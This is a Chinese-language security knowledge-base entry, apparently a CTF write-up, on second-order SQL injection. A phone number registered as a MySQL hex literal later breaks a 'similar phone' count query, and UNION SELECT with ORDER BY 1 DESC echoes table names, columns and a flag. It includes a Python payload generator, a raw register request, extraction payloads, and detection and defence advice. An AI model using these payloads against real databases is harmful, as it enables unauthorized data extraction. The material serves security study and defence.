---
id: web-generic-sqli-register-phone-hex-literal-second-order-union-order-by-desc-first-row
title: 注册手机号二次注入：phone 字段以 0x 十六进制字面量写入 SQL 片段，登录后相似电话查询的 count(*) 被 UNION 注入，用 ORDER BY 1 DESC 把注入行排到首行回显
type: scenario
domain: web
path: web/generic/sqli
technique: register-phone-hex-literal-second-order-count-union-order-by-desc-first-row
tags:
- sqli
- mysql
- second-order
- union-select
- order-by
- hex-literal
- blind-oracle
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1437
  verified_at: '2026-12-20T19:31:47+08:00'
  notes: 已对照原文与截图核对：phone=0x 十六进制投递 SQL 片段、相似电话查询二次注入、union select 配 order by 1 desc 把结果排首行回显、去掉排序对照显示 0 均与截图一致；flag 值已打码；未实际复现
url: /docs/web/generic/sqli/web-generic-sqli-register-phone-hex-literal-second-order-union-order-by-desc-first-row/
draft: false
kb_aliases:
- 手机号二次注入
- 注册电话字段二次注入
- 0x 十六进制字面量写入 payload
- 相似电话查询注入
- count(*) union select 首行回显
- ORDER BY 1 DESC 排首行
---

## 一句话结论

注册接口把 `phone` 写入数据库时处于数值/字面量上下文（或只做数字校验、引号被处理），可用 MySQL 十六进制字面量 `0x<hex>` 投递带引号的 SQL 片段（如 `0x` + `aaa' or 1#` 的 hex），落库后 `phone` 列就是原文的 `aaa' or 1#`；登录后「谁的电话和你类似」的查询把库里的 phone 值拼进 `SELECT count(*) ...` 二次注入，页面上的「有 N 人和你电话相似哦~」就是回显位：`or 1#` 可作布尔确认，`union select <expr> ... order by 1 desc#` 把取数结果顶到首行直接显示出来（不加 `order by 1 desc` 时页面只显示 count 行的 0）。

## 原理

- **第一段（写入）**：`POST /register.php` 的 `phone` 参数提交 `0x61616127206f72203123...`（即 `aaa' or 1#` 的十六进制），注册成功。原文未贴注册处 SQL，但从 payload 不带引号且能被 MySQL 还原为字符串可知：phone 在 INSERT 中属于数值/十六进制字面量上下文（或是数字校验 + 引号过滤），MySQL 会把 `0x...` 当字节串写入 phone 列，存进去的值就是 `aaa' or 1#` 这些原始字符。
- **第二段（读取后拼接）**：登录后页面「查看谁的电话和你类似？」（查询按钮）会读出当前用户的 phone，拼进类似 `SELECT count(*) FROM students WHERE phone ... '<phone>'` 的语句；原文用 MySQL 控制台演示该语句形态：`select count(*) from students where 0 union select "flag";` → 返回两行（count 行的 0 与字符串 `flag`）。
- **布尔确认**：phone 存成 `aaa' or 1#` 后，第二段条件变成 `... 'aaa' or 1#` 恒真，计数为全表行数，页面显示非 0（原文字样「有1人和你电话相似哦~」，此时库里只有刚注册的一个用户），证明注入生效。
- **UNION 取数**：phone 存 `aaa' union select group_concat(table_name) from information_schema.tables where table_schema=database() order by 1 desc#` → 第二段变成 `... 'aaa' union select <expr> order by 1 desc#'`，`union select` 追加一行、`#` 注释掉尾部。
- **为什么要 ORDER BY 1 DESC**：应用只把结果集**第一行**的值填进「有 X 人和你电话相似哦~」。不加排序时第一行是 `count(*)` 的数字 0，页面只显示「有0人…」；加上 `order by 1 desc` 后，UNION 出来的字符串行排在数字行前面成为第一行，表名/列名/flag 就被直接显示在页面上（原文图 15 对照图 12/13/14）。
- 原文取数顺序：表名（`information_schema.tables` group_concat）→ 列名（`information_schema.columns where table_name="flag"`）→ 字段（`union select f14g from flag order by 1 desc#`）→ flag。

## 触发条件

- 存在「用户可控字段安全入库 → 之后从库读出并拼接进另一条 SQL」的二次注入链路（本例为注册 phone → 相似电话查询）；
- 第一段允许用十六进制字面量/无引号形式把带引号的 SQL 片段写进该字段（phone 处于数值/字面量上下文，或只做数字格式校验）；
- 第二段页面的回显位来自查询结果第一行（count 或单个字段），可观察差异；
- MySQL 允许 UNION SELECT 与该位置 ORDER BY。

## 利用步骤

1. 在注册接口把 phone 设为 `0x` + hex(`aaa' or 1#`)，注册成功后登录。
2. 进入「相似电话」查询页点查询：页面显示非 0 人数（布尔逻辑为真），确认二次注入。
3. 把 phone（每次注册新账号）换成表名 payload：`aaa' union select group_concat(table_name) from information_schema.tables where table_schema=database() order by 1 desc#`（整体转 hex 再 `0x` 前缀）。
4. 用 `information_schema.columns where table_name="flag"` 的同类 payload 取列名（原文得 `f14g`）。
5. 用 `aaa' union select f14g from flag order by 1 desc#` 取字段，页面「有 flag{...} 人和你电话相似哦~」即回显。
6. 对照：去掉 `order by 1 desc` 时页面显示「有0人…」，说明第一行是 count 行。

## PoC

```python
# 把 SQL 片段转成 MySQL 十六进制字面量
def hexlit(s): return "0x" + s.encode().hex()

payloads = [
    "aaa' or 1#",
    "aaa' union select group_concat(table_name) from information_schema.tables where table_schema=database() order by 1 desc#",
    'aaa\' union select group_concat(column_name) from information_schema.columns where table_name="flag" order by 1 desc#',
    "aaa' union select f14g from flag order by 1 desc#",
]
for p in payloads:
    print(hexlit(p))
```

```http
POST /register.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

username=u1&password=p1&phone=0x61616127206f72203123&register=Login
```

（`0x61616127206f72203123` 即 `aaa' or 1#` 的十六进制；其余 payload 按上表生成后替换 phone 并换新用户名注册，再登录点查询。）

```sql
-- 原文用 MySQL 控制台演示第二段语句与 ORDER BY 的作用
select count(*) from students where 0 union select "flag";            -- 两行：0、flag（页面显示 0）
select count(*) from students where 0 union select "flag" order by 1 desc;  -- flag 排第一行（页面显示 flag）
```

## 变体与关联

- 变体：十六进制字面量也可写 `X'...'`，或用 `unhex('...')`、`char(...)` 构造字符串；无引号投递在 phone/数字型字段很常见。
- 变体：第二段若是 `LIKE '%...%'` 等其它条件表达式，同样可以闭合后 UNION，并靠 `order by 1 desc` 把字符串行顶到首行。
- 关联：[[web-generic-sqli-second-order-injection]]（二次注入通用原理）、[[web-generic-sqli-session-username-db-value-second-order-or-one]]（session 回读 username 二次注入）、[[web-generic-sqli-union-row-order-by-sort-first-row-echo-blind]]（ORDER BY + 首行回显的另一类用法：排序列比较 oracle）、[[web-generic-sqli-regexp-like-prefix-blind-backslash-escape-hex-login]]（十六进制写法的另一用例）、[[web-generic-sqli-mysql-union-syntax-mutation-bypass]]（UNION 语法变形）。
- 边界：第二段参数化、只取第一行且无法用 ORDER BY 影响行序、或 UNION/注释不可用时，本链不成立，需换布尔/时间盲注。

## 检测与防御

- 防御：所有 SQL 参数化，包括从数据库回读的 phone；phone 做服务端强校验（纯数字、定长）并以参数绑定写入；不要用 `count(*)` 查询结果直接拼进页面文案。
- 检测：phone 列出现非数字、含引号或 `union`/`information_schema` 的记录；注册接口出现 `0x` 开头的 phone；相似查询相关 SQL 日志出现 `union select`、`order by 1 desc`、`group_concat`。
